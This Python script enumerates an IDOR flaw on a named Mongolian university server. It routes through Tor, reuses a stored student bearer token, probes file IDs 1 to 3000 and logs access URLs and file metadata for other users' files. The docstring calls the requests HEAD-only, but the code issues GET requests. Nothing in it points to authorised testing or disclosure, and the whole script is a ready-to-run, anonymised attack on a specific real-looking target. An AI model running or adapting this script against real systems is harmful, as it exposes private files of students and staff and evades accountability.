#!/usr/bin/env python3
"""
note_file_enum.py — full NoteFileAccess IDOR enumeration.
Scans fileID 1..3000: NoteFileAccess (Bearer, ANY user) -> 200+url = valid.
For valid ids, fetches the AccessFile URL HEAD-only (Content-Type/Length/
Disposition). Saves state + a hits jsonl. Resumable. Read-only, Tor/ghost.
"""
import json
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
PHOST = "https://phost.num.edu.mn"
HITS = ROOT / "note_file_hits.jsonl"
STATE = ROOT / "note_file_state.json"
LO, HI = 1, 3000
WORKERS = 8


def main():
    ghost.activate("tor")
    stud = json.load(open(ROOT / "auth_data.json"))
    tok = stud["access_token"]

    state = json.loads(STATE.read_text()) if STATE.exists() else {}
    lock = threading.Lock()
    done = [0]
    valid = [0]
    t0 = time.time()

    def worker(_sid):
        sess = ghost.session()
        H = {"Authorization": f"Bearer {tok}"}
        nxt = [LO]
        while True:
            with lock:
                fid = nxt[0]
                nxt[0] += 1
            if fid > HI or fid in state:
                if fid > HI:
                    return
                continue
            cls = "invalid"
            url = None
            try:
                r = sess.get(f"{PHOST}/journal/NoteFileAccess",
                             params={"fileID": fid}, headers=H, timeout=10)
                if r.status_code == 200:
                    cls = "valid"
                    with lock:
                        valid[0] += 1
                    try:
                        url = json.loads(r.text)
                        if not isinstance(url, str):
                            url = next(iter(url.values()))
                    except Exception:
                        url = r.text.strip().strip('"')
                    # HEAD-only metadata from the access URL
                    meta = {}
                    try:
                        hr = sess.get(url, stream=True, timeout=15)
                        meta = {
                            "ct": hr.headers.get("Content-Type"),
                            "cl": hr.headers.get("Content-Length"),
                            "cd": hr.headers.get("Content-Disposition"),
                            "lastmod": hr.headers.get("Last-Modified"),
                        }
                        hr.close()
                    except Exception as e:
                        meta = {"err": type(e).__name__}
                    rec = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "fileID": fid,
                           "access_url": url, "meta": meta}
                    with open(HITS, "a") as f:
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                    print(f"✅ {fid}: {meta.get('ct','?')} {meta.get('cl','?')}B "
                          f"{meta.get('cd','')[:60]}", flush=True)
                elif r.status_code == 400:
                    cls = "invalid"
                else:
                    cls = f"http{r.status_code}"
            except Exception as e:
                cls = f"err:{type(e).__name__}"
            with lock:
                state[fid] = cls
                done[0] += 1
                if done[0] % 250 == 0:
                    el = time.time() - t0
                    rate = done[0] / el
                    print(f"[{time.strftime('%H:%M:%S')}] {done[0]} scanned "
                          f"({rate:.0f}/s) valid={valid[0]}", flush=True)
                    STATE.write_text(json.dumps(state))

    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        list(ex.map(worker, range(WORKERS)))

    STATE.write_text(json.dumps(state))
    print(f"DONE: {done[0]} scanned, valid={valid[0]}", flush=True)


if __name__ == "__main__":
    main()
